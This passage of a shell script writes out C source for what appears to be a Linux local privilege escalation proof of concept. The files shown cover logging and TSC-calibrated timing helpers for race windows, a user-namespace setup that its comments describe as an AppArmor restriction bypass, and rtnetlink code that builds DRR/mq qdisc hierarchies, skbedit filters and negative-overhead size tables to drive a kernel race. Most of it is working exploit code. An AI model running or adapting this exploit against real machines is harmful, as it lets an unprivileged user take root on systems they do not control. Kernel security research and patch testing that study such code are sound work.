		level = LOG_STEP;
	fprintf(stderr, "[%7.3f] %s ", elapsed, g_log_tags[level]);
	va_start(ap, fmt);
	vfprintf(stderr, fmt, ap);
	va_end(ap);
	fputc('\n', stderr);
	fflush(stderr);
}

void fatal(const char *what)
{
	int saved = errno;

	/* Preserve errno across log formatting and terminate. */
	log_msg(LOG_FAIL, "%s: %s", what, strerror(saved));
	exit(1);
}

void hold_forever(const char *msg)
{
	log_msg(LOG_WARN, "%s", msg);
	/* Ignore termination signals so held pages stay mapped. */
	signal(SIGTERM, SIG_IGN);
	signal(SIGHUP, SIG_IGN);
	signal(SIGINT, SIG_IGN);
	signal(SIGQUIT, SIG_IGN);
	signal(SIGPIPE, SIG_IGN);
	for (;;)
		pause();
}

/* Sleep helper used during slow setup phases. */
void msleep(unsigned int ms)
{
	struct timespec req = {
		.tv_sec = ms / 1000,
		.tv_nsec = (long)(ms % 1000) * 1000000L,
	};

	while (nanosleep(&req, &req) && errno == EINTR)
		;
}

/* Microsecond monotonic clock used for race timing. */
uint64_t now_us(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000ULL + ts.tv_nsec / 1000ULL;
}

/* Busy-wait until an absolute timestamp. */
uint64_t wait_until_us(uint64_t target)
{
	uint64_t now;

	do {
		now = now_us();
	} while (now < target);
	return now;
}

void write_proc(const char *path, const char *text, bool optional)
{
	size_t length = strlen(text), done = 0;
	int fd = open(path, O_WRONLY | O_CLOEXEC);

	/* Missing optional proc files are ignored. */
	if (fd < 0) {
		if (optional && errno == ENOENT)
			return;
		fatal(path);
	}
	/* Handle short writes and EINTR until the buffer is drained. */
	while (done < length) {
		ssize_t count = write(fd, text + done, length - done);

		if (count < 0 && errno == EINTR)
			continue;
		if (count <= 0) {
			if (!count)
				errno = EIO;
			fatal(path);
		}
		done += (size_t)count;
	}
	if (close(fd))
		fatal(path);
}

int write_text_file(const char *path, const char *text)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC);
	size_t len = strlen(text), done = 0;

	/* Best-effort sysctl writer; errors are returned to the caller. */
	if (fd < 0) {
		return -1;
	}
	while (done < len) {
		ssize_t n = write(fd, text + done, len - done);
		if (n <= 0) {
			close(fd);
			return -1;
		}
		done += (size_t)n;
	}
	close(fd);
	return 0;
}

int pin_cpu(int cpu)
{
	cpu_set_t set;

	/* Pin the calling thread to a single online CPU. */
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	return sched_setaffinity(0, sizeof(set), &set);
}

void init_cpu_map(void)
{
	cpu_set_t set;
	g_ncpu = 0;

	/* Enumerate CPUs allowed by the current affinity mask. */
	if (sched_getaffinity(0, sizeof(set), &set) == 0) {
		for (int i = 0; i < CPU_SETSIZE && i < 64; i++) {
			if (CPU_ISSET(i, &set))
				g_cpu_ids[g_ncpu++] = i;
		}
	}
	/* Fall back to CPU0 if affinity enumeration fails. */
	if (g_ncpu <= 0) {
		g_cpu_ids[0] = 0;
		g_ncpu = 1;
	}
}

int cpu_for_role(int role)
{
	/* Map logical role indices onto the discovered CPU list. */
	if (g_ncpu <= 0)
		return 0;
	if (role < 0)
		role = 0;
	return g_cpu_ids[role % g_ncpu];
}

static uint64_t rdtsc_now(void)
{
	/* Read the x86 timestamp counter. */
	uint32_t lo, hi;
	__asm__ __volatile__("rdtsc" : "=a"(lo), "=d"(hi));
	return ((uint64_t)hi << 32) | lo;
}

/* Measure the TSC frequency once so scaled delays track CPU speed. */
void calibrate_tsc(void)
{
	struct timespec a, b;
	uint64_t c0, c1, ns;
	/* Sample TSC over a 5 ms wall-clock interval. */
	clock_gettime(CLOCK_MONOTONIC, &a);
	c0 = rdtsc_now();
	do {
		clock_gettime(CLOCK_MONOTONIC, &b);
	} while ((uint64_t)(b.tv_sec - a.tv_sec) * 1000000000ULL +
		 (uint64_t)(b.tv_nsec - a.tv_nsec) < 5000000ULL);
	c1 = rdtsc_now();
	ns = (uint64_t)(b.tv_sec - a.tv_sec) * 1000000000ULL +
	     (uint64_t)(b.tv_nsec - a.tv_nsec);
	/* Accept only a sane measured frequency. */
	if (ns > 0) {
		uint64_t hz = (uint64_t)(((__uint128_t)(c1 - c0) * 1000000000ULL) / ns);
		if (hz > 100000000ULL && hz < 20000000000ULL)
			g_tsc_hz = hz;
	}
}

/* Reference-microsecond sleep, rescaled by the calibrated TSC. */
void scaled_sleep_us(unsigned int ref_us)
{
	uint64_t cycles, ns;
	struct timespec ts;
	if (!ref_us)
		return;
	/* Convert reference microseconds to calibrated wall nanoseconds. */
	cycles = ((__uint128_t)ref_us * REF_TSC_HZ) / 1000000ULL;
	ns = (uint64_t)(((__uint128_t)cycles * 1000000000ULL) / g_tsc_hz);
	ts.tv_sec = (time_t)(ns / 1000000000ULL);
	ts.tv_nsec = (long)(ns % 1000000000ULL);
	while (nanosleep(&ts, &ts) && errno == EINTR)
		;
}

/* Sub-millisecond TSC spin used on hot race paths. */
void tsc_spin_ref_us(unsigned int ref_us)
{
	/* Convert reference microseconds to TSC cycles and spin. */
	uint64_t cycles = ((__uint128_t)ref_us * REF_TSC_HZ) / 1000000ULL;
	uint64_t start = rdtsc_now();
	while (rdtsc_now() - start < cycles)
		__asm__ __volatile__("pause" ::: "memory");
}

uint64_t get_available_mem_mb(void)
{
	FILE *f = fopen("/proc/meminfo", "r");
	char line[256];
	unsigned long kb = 0;

	/* Prefer MemAvailable, then fall back to sysinfo and a safe default. */
	if (f) {
		while (fgets(line, sizeof(line), f)) {
			if (sscanf(line, "MemAvailable: %lu kB", &kb) == 1)
				break;
		}
		fclose(f);
	}
	if (!kb) {
		struct sysinfo si;
		if (sysinfo(&si) == 0)
			kb = (unsigned long)((uint64_t)si.freeram * si.mem_unit / 1024ULL);
	}
	if (!kb)
		kb = 2ULL * 1024 * 1024;
	return kb / 1024ULL;
}

uint16_t ip_checksum(const void *data, size_t len)
{
	const uint16_t *p = data;
	uint32_t sum = 0;

	/* Sum 16-bit words, fold carries, then complement. */
	while (len > 1) {
		sum += *p++;
		len -= 2;
	}
	if (len)
		sum += *(const uint8_t *)p;
	while (sum >> 16)
		sum = (sum & 0xffff) + (sum >> 16);
	return (uint16_t)~sum;
}
__LPE_SRC_EOF_CORE_UTIL_C__

cat > "$D/core/userns.c" <<'__LPE_SRC_EOF_CORE_USERNS_C__'
#include "poc.h"

/*
 * AppArmor userns bypass: the child creates the user namespace and is
 * transitioned to the restricted unprivileged_userns profile.  The parent
 * stays unconfined, writes the child's uid/gid maps, and enters through
 * setns(), which does not invoke userns_create again.
 */

void private_namespaces(void)
{
	uid_t uid = getuid();
	gid_t gid = getgid();
	char map[80], path[64], ch;
	int syncfd[2], nsfd;
	pid_t pid;

	log_step("entering user namespace (outer uid=%u gid=%u)",
		 (unsigned)uid, (unsigned)gid);
	/* Sync pipe reports when the child has created its userns. */
	if (pipe2(syncfd, O_CLOEXEC))
		fatal("namespace setup failed");
	pid = fork();
	if (pid < 0)
		fatal("namespace setup failed");
	if (pid == 0) {
		/* Child creates the userns, reports it, then waits to be mapped. */
		close(syncfd[0]);
		if (unshare(CLONE_NEWUSER))
			_exit(100);
		if (write(syncfd[1], "R", 1) != 1)
			_exit(101);
		close(syncfd[1]);
		for (;;)
			pause();
	}
	/* Parent waits for the child's unshare before writing its maps. */
	close(syncfd[1]);
	if (read(syncfd[0], &ch, 1) != 1)
		fatal("namespace setup failed");
	close(syncfd[0]);

	/* Deny setgroups, then map namespace uid/gid 0 to the outer ids. */
	snprintf(path, sizeof(path), "/proc/%d/setgroups", (int)pid);
	write_proc(path, "deny\n", true);
	snprintf(map, sizeof(map), "0 %lu 1\n", (unsigned long)uid);
	snprintf(path, sizeof(path), "/proc/%d/uid_map", (int)pid);
	write_proc(path, map, false);
	snprintf(map, sizeof(map), "0 %lu 1\n", (unsigned long)gid);
	snprintf(path, sizeof(path), "/proc/%d/gid_map", (int)pid);
	write_proc(path, map, false);
	/* Pin the new userns via nsfs and reap the helper child. */
	snprintf(path, sizeof(path), "/proc/%d/ns/user", (int)pid);
	nsfd = open(path, O_RDONLY | O_CLOEXEC);
	if (nsfd < 0)
		fatal("namespace setup failed");
	kill(pid, SIGKILL);
	waitpid(pid, NULL, 0);
	/* Join via nsfs so the unconfined AppArmor label is preserved. */
	if (setns(nsfd, CLONE_NEWUSER))
		fatal("namespace setup failed");
	close(nsfd);
	/* Become uid/gid 0 inside the new userns. */
	if (setresgid(0, 0, 0) || setresuid(0, 0, 0))
		fatal("namespace setup failed");
	log_ok("user namespace ready (uid=%d gid=%d)", getuid(), getgid());
	/* Fresh netns for the private qdisc topology. */
	log_step("entering network namespace");
	if (unshare(CLONE_NEWNET))
		fatal("namespace setup failed");
}
__LPE_SRC_EOF_CORE_USERNS_C__

cat > "$D/net/netlink.c" <<'__LPE_SRC_EOF_NET_NETLINK_C__'
#include "poc.h"

/*
 * rtnetlink and network-device helpers: route sockets, veth pairs, mq/DRR
 * qdiscs and classes, matchall/skbedit filters, forwarding namespaces, and
 * stats queries used by the race timing logic.
 */

static void request_init(struct request *r, unsigned int type,
			 unsigned int flags, size_t payload)
{
	/* Zero request and fill in header with ACK requested. */
	memset(r, 0, sizeof(*r));
	r->n.nlmsg_len = NLMSG_LENGTH(payload);
	r->n.nlmsg_type = (unsigned short)type;
	r->n.nlmsg_flags = (unsigned short)(NLM_F_REQUEST | NLM_F_ACK | flags);
}

void request_tc(struct request *r, unsigned int type,
		       unsigned int flags, int index, uint32_t handle,
		       uint32_t parent)
{
	/* Build a tcmsg with interface and qdisc/class handles. */
	request_init(r, type, flags, sizeof(r->u.tc));
	r->u.tc.tcm_family = AF_UNSPEC;
	r->u.tc.tcm_ifindex = index;
	r->u.tc.tcm_handle = handle;
	r->u.tc.tcm_parent = parent;
}

struct rtattr *add_attr(struct request *r, unsigned int type,
			       const void *data, size_t size)
{
	size_t offset = NLMSG_ALIGN(r->n.nlmsg_len);
	size_t length = RTA_LENGTH(size);
	struct rtattr *a;

	/* Guarantee the attribute and alignment fit in the request buffer. */
	if (size > UINT16_MAX - RTA_LENGTH(0) || offset > sizeof(*r) ||
	    RTA_ALIGN(length) > sizeof(*r) - offset) {
		errno = EMSGSIZE;
		fatal("netlink request capacity");
	}
	/* Write the header and payload, then advance the message length. */
	a = (struct rtattr *)((unsigned char *)r + offset);
	a->rta_type = (unsigned short)type;
	a->rta_len = (unsigned short)length;
	if (size)
		memcpy(RTA_DATA(a), data, size);
	memset((unsigned char *)a + length, 0, RTA_ALIGN(length) - length);
	r->n.nlmsg_len = (uint32_t)(offset + RTA_ALIGN(length));
	return a;
}

struct rtattr *nest_start(struct request *r, unsigned int type)
{
	/* Reserve a nested attribute whose length is patched by end_nest(). */
	return add_attr(r, type | NLA_F_NESTED, NULL, 0);
}

void add_string(struct request *r, unsigned int type, const char *s)
{
	/* String attributes are NUL-terminated. */
	add_attr(r, type, s, strlen(s) + 1);
}

void end_nest(struct request *r, struct rtattr *nest)
{
	/* Patch the nested attribute's total length. */
	nest->rta_len = (unsigned short)
		((unsigned char *)r + r->n.nlmsg_len - (unsigned char *)nest);
}

int route_open(struct route *nl)
{
	struct sockaddr_nl address = { .nl_family = AF_NETLINK };
	struct timeval timeout = { .tv_sec = 60 };
	int saved;

	/* Open a route netlink socket and bound blocking timeouts. */
	nl->seq = 0;
	nl->fd = socket(AF_NETLINK, SOCK_RAW | SOCK_CLOEXEC, NETLINK_ROUTE);
	if (nl->fd < 0)
		return -1;
	if (bind(nl->fd, (struct sockaddr *)&address, sizeof(address)) ||
	    setsockopt(nl->fd, SOL_SOCKET, SO_RCVTIMEO,
		       &timeout, sizeof(timeout)) ||
	    setsockopt(nl->fd, SOL_SOCKET, SO_SNDTIMEO,
		       &timeout, sizeof(timeout))) {
		saved = errno;
		close(nl->fd);
		nl->fd = -1;
		errno = saved;
		return -1;
	}
	return 0;
}

static int transmit(struct route *nl, struct request *r)
{
	struct sockaddr_nl kernel = { .nl_family = AF_NETLINK };
	ssize_t sent;

	/* Assign the next sequence number and send the full message. */
	r->n.nlmsg_seq = ++nl->seq;
	do {
		sent = sendto(nl->fd, r, r->n.nlmsg_len, 0,
			      (struct sockaddr *)&kernel, sizeof(kernel));
	} while (sent < 0 && errno == EINTR);
	if (sent < 0)
		return -1;
	if ((size_t)sent != r->n.nlmsg_len) {
		errno = EIO;
		return -1;
	}
	return 0;
}

ssize_t receive(struct route *nl, void *buffer, size_t capacity)
{
	struct sockaddr_nl sender = {0};
	struct iovec iov = { .iov_base = buffer, .iov_len = capacity };
	struct msghdr msg = {
		.msg_name = &sender,
		.msg_namelen = sizeof(sender),
		.msg_iov = &iov,
		.msg_iovlen = 1,
	};
	ssize_t count;

	/* Receive one datagram from the kernel. */
	do {
		count = recvmsg(nl->fd, &msg, 0);
	} while (count < 0 && errno == EINTR);
	if (count < 0)
		return -1;
	/* Reject empty, truncated, or non-kernel messages. */
	if (!count || (msg.msg_flags & MSG_TRUNC) || sender.nl_pid != 0) {
		errno = EPROTO;
		return -1;
	}
	return count;
}

int parse_ack(const struct nlmsghdr *h, char *ext, size_t extlen)
{
	const struct nlmsgerr *e;
	int err;

	/* Decode the ACK error code and optional extended message text. */
	ext[0] = '\0';
	if (NLMSG_PAYLOAD(h, 0) < sizeof(struct nlmsgerr)) {
		errno = EPROTO;
		return -1;
	}
	e = NLMSG_DATA(h);
	err = e->error;
	if (!err)
		return 0;
	errno = -err;
	if ((h->nlmsg_flags & NLM_F_ACK_TLVS) &&
	    h->nlmsg_len > NLMSG_HDRLEN + sizeof(struct nlmsgerr)) {
		size_t off = NLMSG_ALIGN(NLMSG_HDRLEN +
					 sizeof(struct nlmsgerr)) +
			     NLMSG_ALIGN(e->msg.nlmsg_len);
		const unsigned char *base = (const unsigned char *)h;

		if (off < h->nlmsg_len) {
			int len = (int)(h->nlmsg_len - off);
			struct rtattr *a = (struct rtattr *)(base + off);

			for (; RTA_OK(a, len); a = RTA_NEXT(a, len)) {
				if ((a->rta_type & NLA_TYPE_MASK) ==
				    NLMSGERR_ATTR_MSG &&
				    RTA_PAYLOAD(a) > 0) {
					size_t n = RTA_PAYLOAD(a);

					if (n >= extlen)
						n = extlen - 1;
					memcpy(ext, RTA_DATA(a), n);
					ext[n] = '\0';
					break;
				}
			}
		}
	}
	return -1;
}

int transact(struct route *nl, struct request *r)
{
	union {
		struct nlmsghdr align;
		unsigned char bytes[65536];
	} buffer;

	/* Send the request and wait for its matching ACK. */
	if (transmit(nl, r))
		return -1;
	for (;;) {
		ssize_t count = receive(nl, buffer.bytes, sizeof(buffer.bytes));
		struct nlmsghdr *h;
		int remaining;

		if (count < 0)
			return -1;
		remaining = (int)count;
		for (h = (struct nlmsghdr *)buffer.bytes; NLMSG_OK(h, remaining);
		     h = NLMSG_NEXT(h, remaining)) {
			if (h->nlmsg_seq == nl->seq &&
			    h->nlmsg_type == NLMSG_ERROR) {
				char ext[256];

				return parse_ack(h, ext, sizeof(ext));
			}
		}
		/* Partial/unrelated datagrams are not a valid ACK. */
		if (remaining) {
			errno = EPROTO;
			return -1;
		}
	}
}

/* Wrap transact() so callers can attach context to failure messages. */
static int transact_log(struct route *nl, struct request *r,
			const char *what, const char *label)
{
	int saved;

	/* Delegate the exchange, then log context on failure. */
	if (!transact(nl, r))
		return 0;
	saved = errno;
	log_fail("%s%s%s: %s", what ? what : "netlink",
		 label ? " " : "", label ? label : "", strerror(saved));
	errno = saved;
	return -1;
}

/* Create a veth pair with per-queue TX support. */
int create_veth_pair(struct route *nl, const char *name,
			    const char *peer_name, int queues)
{
	struct request r;
	struct rtattr *info, *data, *peer;
	struct ifinfomsg peer_info = { .ifi_family = AF_UNSPEC };
	uint32_t queue_length = 10000;
	uint32_t nq = (uint32_t)queues;
	size_t offset;
	char label[64];

	/* Build RTM_NEWLINK with veth kind and peer information. */
	snprintf(label, sizeof(label), "create veth %s/%s q=%d", name, peer_name, queues);
	request_init(&r, RTM_NEWLINK, NLM_F_CREATE | NLM_F_EXCL,
		     sizeof(r.u.link));
	r.u.link.ifi_family = AF_UNSPEC;
	add_string(&r, IFLA_IFNAME, name);
	add_attr(&r, IFLA_TXQLEN, &queue_length, sizeof(queue_length));
	add_attr(&r, IFLA_NUM_TX_QUEUES, &nq, sizeof(nq));
	info = nest_start(&r, IFLA_LINKINFO);
	add_string(&r, IFLA_INFO_KIND, "veth");
	/* Nest peer ifinfomsg inside LINKINFO/DATA/VETH_INFO_PEER. */
	data = nest_start(&r, IFLA_INFO_DATA);
	peer = nest_start(&r, VETH_INFO_PEER);
	offset = NLMSG_ALIGN(r.n.nlmsg_len);
	memcpy((unsigned char *)&r + offset, &peer_info, sizeof(peer_info));
	r.n.nlmsg_len = (uint32_t)(offset + sizeof(peer_info));
	add_string(&r, IFLA_IFNAME, peer_name);
	end_nest(&r, peer);
	end_nest(&r, data);
	end_nest(&r, info);
	return transact_log(nl, &r, label, NULL);
}

int create_veth(struct route *nl, int queues)
{
	/* Create the default dnrtx/dnrrx veth pair. */
	return create_veth_pair(nl, TX, RX, queues);
}

int link_up(struct route *nl, int index, const char *label)
{
	struct request r;

	/* Set IFF_UP on the selected interface. */
	request_init(&r, RTM_NEWLINK, 0, sizeof(r.u.link));
	r.u.link.ifi_family = AF_UNSPEC;
	r.u.link.ifi_index = index;
	r.u.link.ifi_flags = IFF_UP;
	r.u.link.ifi_change = IFF_UP;
	return transact_log(nl, &r, label, NULL);
}

int get_mac(const char *name, unsigned char mac[ETH_ALEN])
{
	struct ifreq ifr = {0};
	/* Query the interface MAC via SIOCGIFHWADDR. */
	int fd = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);

	if (fd < 0)
		return -1;
	snprintf(ifr.ifr_name, sizeof(ifr.ifr_name), "%s", name);
	if (ioctl(fd, SIOCGIFHWADDR, &ifr)) {
		int saved = errno;

		close(fd);
		errno = saved;
		return -1;
	}
	close(fd);
	if (ifr.ifr_hwaddr.sa_family != ARPHRD_ETHER) {
		errno = EPROTOTYPE;
		return -1;
	}
	memcpy(mac, ifr.ifr_hwaddr.sa_data, ETH_ALEN);
	return 0;
}

int del_root_quiet(struct route *nl, int index)
{
	struct request r;

	/* Delete the root qdisc; tolerate a missing/invalid one. */
	request_tc(&r, RTM_DELQDISC, 0, index, 0, TC_H_ROOT);
	if (transact(nl, &r)) {
		if (errno != ENOENT && errno != EINVAL && errno != ENODEV)
			return -1;
	}
	return 0;
}

int del_qdisc_parent_quiet(struct route *nl, int index,
				  uint32_t parent, uint32_t handle)
{
	struct request r;

	/* Quietly delete a child qdisc at parent. */
	request_tc(&r, RTM_DELQDISC, 0, index, handle, parent);
	return transact(nl, &r);
}

/* Install an mq root with one drr qdisc per TX queue. */
int create_mq_root(struct route *nl, int index)
{
	struct request r;

	/* Attach the mq root qdisc using handle 30:. */
	request_tc(&r, RTM_NEWQDISC, NLM_F_CREATE | NLM_F_EXCL,
		   index, MQ_HANDLE, TC_H_ROOT);
	add_string(&r, TCA_KIND, "mq");
	return transact_log(nl, &r, "create mq root 30:", NULL);
}

/* DRR qdisc/class helpers used to build the X/X'/Z/W hierarchy. */
int create_drr_qdisc(struct route *nl, int index, uint32_t parent,
			    uint32_t handle, const char *label)
{
	struct request r;

	/* Add a drr qdisc at the requested parent/handle. */
	request_tc(&r, RTM_NEWQDISC, NLM_F_CREATE | NLM_F_EXCL,
		   index, handle, parent);
	add_string(&r, TCA_KIND, "drr");
	return transact_log(nl, &r, "create drr qdisc", label);
}

int create_qdisc_kind(struct route *nl, int index, uint32_t parent,
			     uint32_t handle, unsigned int flags,
			     const char *kind, const char *label)
{
	struct request r;

	/* Create or replace a qdisc with an arbitrary kind. */
	request_tc(&r, RTM_NEWQDISC, flags, index, handle, parent);
	add_string(&r, TCA_KIND, kind);
	return transact_log(nl, &r, "create qdisc", label);
}

int link_drr_qdisc_replace(struct route *nl, int index, uint32_t parent,
				  uint32_t handle, const char *label)
{
	struct request r;

	/* REPLACE relinks an existing drr qdisc under a new parent. */
	request_tc(&r, RTM_NEWQDISC, NLM_F_REPLACE, index, handle, parent);
	add_string(&r, TCA_KIND, "drr");
	return transact_log(nl, &r, "relink existing drr qdisc", label);
}

int create_drr_class_q(struct route *nl, int index, uint32_t qdisc_handle,
			      uint32_t classid, unsigned int flags,
			      uint32_t quantum, const char *label, bool log_ok)
{
	struct request r;
	struct rtattr *options;

	/* Create/change a drr class with an explicit quantum. */
	request_tc(&r, RTM_NEWTCLASS, flags, index, classid, qdisc_handle);
	add_string(&r, TCA_KIND, "drr");
	options = nest_start(&r, TCA_OPTIONS);
	add_attr(&r, TCA_DRR_QUANTUM, &quantum, sizeof(quantum));
	end_nest(&r, options);
	if (log_ok)
		return transact_log(nl, &r, "create drr class", label);
	return transact(nl, &r);
}

int create_drr_class(struct route *nl, int index, uint32_t qdisc_handle,
			    uint32_t classid, unsigned int flags,
			    const char *label, bool log_ok)
{
	/* Default-quantum drr class wrapper. */
	return create_drr_class_q(nl, index, qdisc_handle, classid, flags,
				  1500, label, log_ok);
}

int delete_drr_class(struct route *nl, int index,
			    uint32_t qdisc_handle, uint32_t classid)
{
	struct request r;

	/* Delete one drr class. */
	request_tc(&r, RTM_DELTCLASS, 0, index, classid, qdisc_handle);
	return transact(nl, &r);
}

int add_matchall_classid(struct route *nl, int index,
				uint32_t qdisc_handle, uint32_t classid,
				unsigned int prio, const char *label)
{
	struct request r;
	struct rtattr *options;
	uint32_t flowid = classid;

	/* Add matchall filter mapping all traffic to the target classid. */
	request_tc(&r, RTM_NEWTFILTER, NLM_F_CREATE | NLM_F_EXCL,
		   index, 0, qdisc_handle);
	r.u.tc.tcm_info = (prio << 16) | htons(ETH_P_ALL);
	add_string(&r, TCA_KIND, "matchall");
	options = nest_start(&r, TCA_OPTIONS);
	add_attr(&r, TCA_MATCHALL_CLASSID, &flowid, sizeof(flowid));
	end_nest(&r, options);
	return transact_log(nl, &r, "add matchall classid filter", label);
}

/* clsact + matchall + skbedit: steer egress packets to a selected TXQ. */
int setup_egress_qm(struct route *nl, int index, unsigned int queue)
{
	struct request r;
	struct rtattr *options, *acts, *act1, *actopts;
	struct tc_skbedit parm;
	uint16_t qm = (uint16_t)queue;

	/* Install clsact, then steer all egress through skbedit queue_mapping. */
	request_tc(&r, RTM_NEWQDISC, NLM_F_CREATE | NLM_F_EXCL,
		   index, TC_H_MAKE(TC_H_CLSACT, 0), TC_H_CLSACT);
	add_string(&r, TCA_KIND, "clsact");
	if (transact_log(nl, &r, "create clsact", NULL))
		return -1;

	request_tc(&r, RTM_NEWTFILTER, NLM_F_CREATE | NLM_F_EXCL,
		   index, 0,
		   TC_H_MAKE(TC_H_MAJ(TC_H_CLSACT), TC_H_MIN_EGRESS));
	r.u.tc.tcm_info = (1U << 16) | htons(ETH_P_ALL);
	add_string(&r, TCA_KIND, "matchall");
	options = nest_start(&r, TCA_OPTIONS);
	acts = nest_start(&r, TCA_MATCHALL_ACT);
	act1 = add_attr(&r, 1 | NLA_F_NESTED, NULL, 0);
	add_string(&r, TCA_ACT_KIND, "skbedit");
	actopts = nest_start(&r, TCA_ACT_OPTIONS);
	memset(&parm, 0, sizeof(parm));
	parm.action = TC_ACT_PIPE;
	add_attr(&r, TCA_SKBEDIT_PARMS, &parm, sizeof(parm));
	add_attr(&r, TCA_SKBEDIT_QUEUE_MAPPING, &qm, sizeof(qm));
	end_nest(&r, actopts);
	end_nest(&r, act1);
	end_nest(&r, acts);
	end_nest(&r, options);
	if (transact_log(nl, &r, "create egress matchall+skbedit qm=0", NULL))
		return -1;
	return 0;
}

int setup_egress_mark(struct route *nl, int index, uint32_t mark,
			     const char *label)
{
	struct request r;
	struct rtattr *options, *acts, *act1, *actopts;
	struct tc_skbedit parm;

	/* Install clsact, then attach skbedit mark to all egress traffic. */
	request_tc(&r, RTM_NEWQDISC, NLM_F_CREATE | NLM_F_EXCL,
		   index, TC_H_MAKE(TC_H_CLSACT, 0), TC_H_CLSACT);
	add_string(&r, TCA_KIND, "clsact");
	if (transact_log(nl, &r, label, NULL))
		return -1;

	request_tc(&r, RTM_NEWTFILTER, NLM_F_CREATE | NLM_F_EXCL,
		   index, 0,
		   TC_H_MAKE(TC_H_MAJ(TC_H_CLSACT), TC_H_MIN_EGRESS));
	r.u.tc.tcm_info = (1U << 16) | htons(ETH_P_ALL);
	add_string(&r, TCA_KIND, "matchall");
	options = nest_start(&r, TCA_OPTIONS);
	acts = nest_start(&r, TCA_MATCHALL_ACT);
	act1 = add_attr(&r, 1 | NLA_F_NESTED, NULL, 0);
	add_string(&r, TCA_ACT_KIND, "skbedit");
	actopts = nest_start(&r, TCA_ACT_OPTIONS);
	memset(&parm, 0, sizeof(parm));
	parm.action = TC_ACT_PIPE;
	add_attr(&r, TCA_SKBEDIT_PARMS, &parm, sizeof(parm));
	add_attr(&r, TCA_SKBEDIT_MARK, &mark, sizeof(mark));
	end_nest(&r, actopts);
	end_nest(&r, act1);
	end_nest(&r, acts);
	end_nest(&r, options);
	return transact_log(nl, &r, "create egress matchall+skbedit mark", NULL);
}

static struct rtattr *find_attr(struct rtattr *a, int remaining,
				unsigned int type)
{
	/* Walk a flat rtattr list looking for the requested type. */
	for (; RTA_OK(a, remaining); a = RTA_NEXT(a, remaining))
		if ((a->rta_type & NLA_TYPE_MASK) == type)
			return a;
	return NULL;
}

/* Query dumps are used by the watcher to track guard/cl2 queue depths. */
int read_tclass_stats(struct route *nl, int index, uint32_t qdisc_handle,
			     uint32_t classid, struct qstats *out)
{
	struct request r;
	union {
		struct nlmsghdr align;
		unsigned char bytes[65536];
	} buffer;

	/* Request a class dump for the selected qdisc. */
	memset(out, 0, sizeof(*out));
	request_tc(&r, RTM_GETTCLASS, 0, index, 0, qdisc_handle);
	r.n.nlmsg_flags = NLM_F_REQUEST | NLM_F_DUMP;
	if (transmit(nl, &r))
		return -1;
	for (;;) {
		ssize_t count = receive(nl, buffer.bytes, sizeof(buffer.bytes));
		struct nlmsghdr *h;
		int remaining;

		if (count < 0)
			return -1;
		remaining = (int)count;
		for (h = (struct nlmsghdr *)buffer.bytes; NLMSG_OK(h, remaining);
		     h = NLMSG_NEXT(h, remaining)) {
			struct tcmsg *t;
			struct rtattr *stats2, *queue;
			struct gnet_stats_queue q;
			int length;

			/* Only inspect replies for this dump. */
			if (h->nlmsg_seq != nl->seq)
				continue;
			if (h->nlmsg_flags & NLM_F_DUMP_INTR) {
				errno = EINTR;
				return -1;
			}
			if (h->nlmsg_type == NLMSG_ERROR) {
				char ext[128];
				if (parse_ack(h, ext, sizeof(ext)))
					return -1;
			}
			if (h->nlmsg_type == NLMSG_DONE)
				return 0;
			if (h->nlmsg_type != RTM_NEWTCLASS)
				continue;
			if (NLMSG_PAYLOAD(h, 0) < sizeof(*t))
				continue;
			/* Decode nested stats for the requested classid. */
			t = NLMSG_DATA(h);
			if (t->tcm_handle != classid)
				continue;
			length = (int)TCA_PAYLOAD(h);
			stats2 = find_attr(TCA_RTA(t), length, TCA_STATS2);
			if (!stats2)
				continue;
			queue = find_attr(RTA_DATA(stats2), (int)RTA_PAYLOAD(stats2),
					  TCA_STATS_QUEUE);
			if (queue && RTA_PAYLOAD(queue) >= sizeof(q)) {
				memcpy(&q, RTA_DATA(queue), sizeof(q));
				out->qlen = q.qlen;
			}
			/* Mark that valid stats were found. */
			out->have = true;
		}
		if (remaining) {
			errno = EPROTO;
			return -1;
		}
	}
}

int change_qdisc_stab(struct route *nl, int index, uint32_t parent,
			     uint32_t handle, int overhead, const char *label)
{
	struct request r;
	struct rtattr *stab;
	struct tc_sizespec sz;

	/* Attach a size table with the requested (possibly negative) overhead. */
	memset(&sz, 0, sizeof(sz));
	sz.overhead = overhead;
	sz.tsize = 0;
	request_tc(&r, RTM_NEWQDISC, 0, index, handle, parent);
	add_string(&r, TCA_KIND, "drr");
	stab = nest_start(&r, TCA_STAB);
	add_attr(&r, TCA_STAB_BASE, &sz, sizeof(sz));
	end_nest(&r, stab);
	return transact_log(nl, &r, label, NULL);
}

static int move_link_netns(struct route *nl, int index, int nsfd)
{
	struct request r;
	struct ifinfomsg *ifi;

	/* Move the interface into the netns referred to by nsfd. */
	request_init(&r, RTM_NEWLINK, 0, sizeof(*ifi));
	ifi = (struct ifinfomsg *)&r.u;
	ifi->ifi_family = AF_UNSPEC;
	ifi->ifi_index = index;
	add_attr(&r, IFLA_NET_NS_FD, &nsfd, sizeof(nsfd));
	return transact_log(nl, &r, "move link to netns", NULL);
}

static int add_addr4(struct route *nl, int index, uint32_t addr, int plen)
{
	struct request r;
	struct ifaddrmsg *ifa;

	/* Add an IPv4 address/prefix to an interface. */
	request_init(&r, RTM_NEWADDR, NLM_F_CREATE | NLM_F_EXCL, sizeof(*ifa));
	ifa = (struct ifaddrmsg *)&r.u;
	ifa->ifa_family = AF_INET;
	ifa->ifa_prefixlen = (unsigned char)plen;
	ifa->ifa_scope = RT_SCOPE_UNIVERSE;
	ifa->ifa_index = (unsigned int)index;
	add_attr(&r, IFA_LOCAL, &addr, sizeof(addr));
	add_attr(&r, IFA_ADDRESS, &addr, sizeof(addr));
	return transact_log(nl, &r, "add IPv4 address", NULL);
}

static int add_route4(struct route *nl, int index, uint32_t dst, int plen)
{
	struct request r;
	struct rtmsg *rtm;

	/* Add an on-link IPv4 route through the interface. */
	request_init(&r, RTM_NEWROUTE, NLM_F_CREATE | NLM_F_EXCL, sizeof(*rtm));
	rtm = (struct rtmsg *)&r.u;
	rtm->rtm_family = AF_INET;
	rtm->rtm_dst_len = (unsigned char)plen;
	rtm->rtm_table = RT_TABLE_MAIN;
	rtm->rtm_protocol = RTPROT_BOOT;
	rtm->rtm_scope = RT_SCOPE_LINK;
